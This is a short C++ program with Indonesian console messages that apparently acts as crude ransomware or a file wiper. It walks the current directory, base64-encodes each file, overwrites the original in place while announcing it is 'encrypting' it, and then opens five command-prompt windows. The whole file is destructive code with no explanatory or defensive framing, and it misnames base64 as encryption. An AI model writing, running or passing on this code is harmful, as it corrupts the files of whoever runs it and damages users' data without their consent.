#include <iostream>
#include <fstream>
#include <sstream>
#include <dirent.h>
#include <cstdlib>

std::string encodeBase64(const std::string& filePath) {
    std::ifstream file(filePath, std::ios::binary);
    if (!file.is_open()) {
        return "";
    }

    std::ostringstream oss;
    oss << file.rdbuf();
    std::string fileContent = oss.str();

    const std::string base64Chars = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    std::string encoded;
    int val = 0, valb = -6;
    for (unsigned char c : fileContent) {
        val = (val << 8) + c;
        valb += 8;
        while (valb >= 0) {
            encoded.push_back(base64Chars[(val >> valb) & 0x3F]);
            valb -= 6;
        }
    }
    if (valb > -6) {
        encoded.push_back(base64Chars[((val << 8) >> (valb + 8)) & 0x3F]);
    }
    while (encoded.size() % 4) {
        encoded.push_back('=');
    }
    return encoded;
}

int main() {
    const char* folderPath = "."; 
    DIR* dir = opendir(folderPath);

    if (dir == nullptr) {
        std::cerr << "Gagal membuka direktori: " << folderPath << std::endl;
        return 1;
    }

    struct dirent* entry;
    while ((entry = readdir(dir)) != nullptr) {
        std::string fileName = entry->d_name;

        if (fileName == "." || fileName == "..") {
            continue;
        }

        std::cout << "Mengenkripsi file: " << fileName << std::endl;
        std::string encoded = encodeBase64(fileName);

        std::ofstream outFile(fileName, std::ios::binary); 
        if (outFile.is_open()) {
            outFile << encoded; 
            outFile.close();
        } else {
            std::cerr << "Gagal membuka file untuk menulis: " << fileName << std::endl;
        }
    }

    closedir(dir);

    for (int i = 0; i < 5; ++i) {
        system("start cmd.exe");
    }

    std::cout << "Enkripsi selesai. Program selesai." << std::endl;

    return 0;
}